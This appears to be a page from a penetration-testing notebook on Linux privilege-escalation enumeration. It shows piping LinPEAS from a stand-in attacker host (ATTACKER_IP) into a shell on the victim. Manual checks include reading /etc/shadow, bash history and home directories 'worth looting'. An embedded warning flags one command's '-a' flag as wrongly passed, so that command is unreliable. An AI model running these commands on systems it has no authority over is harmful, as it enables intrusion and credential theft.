---
title: Enumeration
description: Automated enumeration scripts first, then the manual system, user and context checks that decide which escalation path applies.
status: needs-review
origin: privilege-escalation/linux-privesc.md §1–2
related:
  - linux-privilege-escalation/sudo
  - linux-privilege-escalation/suid-and-capabilities
  - linux-privilege-escalation/credential-hunting
sources:
  - peass-ng
---

## Automated enumeration

```bash
# LinPEAS (most complete). Serve from attacker, pull on victim.
attacker$ python3 -m http.server 80
victim$  curl -s http://ATTACKER_IP/linpeas.sh | sh
victim$  curl -s http://ATTACKER_IP/linpeas.sh | sh -a 2>&1 | tee /tmp/lp.txt   # thorough

# Others
victim$  ./linenum.sh -t
victim$  ./lse.sh -l1                    # linux-smart-enumeration
victim$  ./pspy64                         # watch processes/cron without root
```

> [!WARNING]
> **Needs review:** in `curl … | sh -a`, the `-a` is taken by `sh` itself (its allexport
> option) and is not passed to LinPEAS. Options for a script read from
> standard input are normally passed as `sh -s -- -a`. Confirm the option
> against the PEASS-ng documentation.

## Manual system / context enumeration

```bash
id; whoami; groups
hostname; uname -a; cat /etc/os-release
cat /proc/version
cat /etc/issue
sudo -V                                   # sudo version (CVE lookup)
arch; lscpu
env; cat /etc/profile; cat ~/.bashrc ~/.bash_profile 2>/dev/null
history; cat ~/.bash_history
cat /etc/passwd; cat /etc/group
cat /etc/shadow 2>/dev/null               # if readable = instant win
ls -la /etc/shadow /etc/passwd
getcap -r / 2>/dev/null                   # file capabilities
```

Users with shells / home dirs worth looting:
```bash
grep -vE "nologin|false" /etc/passwd
ls -la /home/*; ls -la /root 2>/dev/null
```
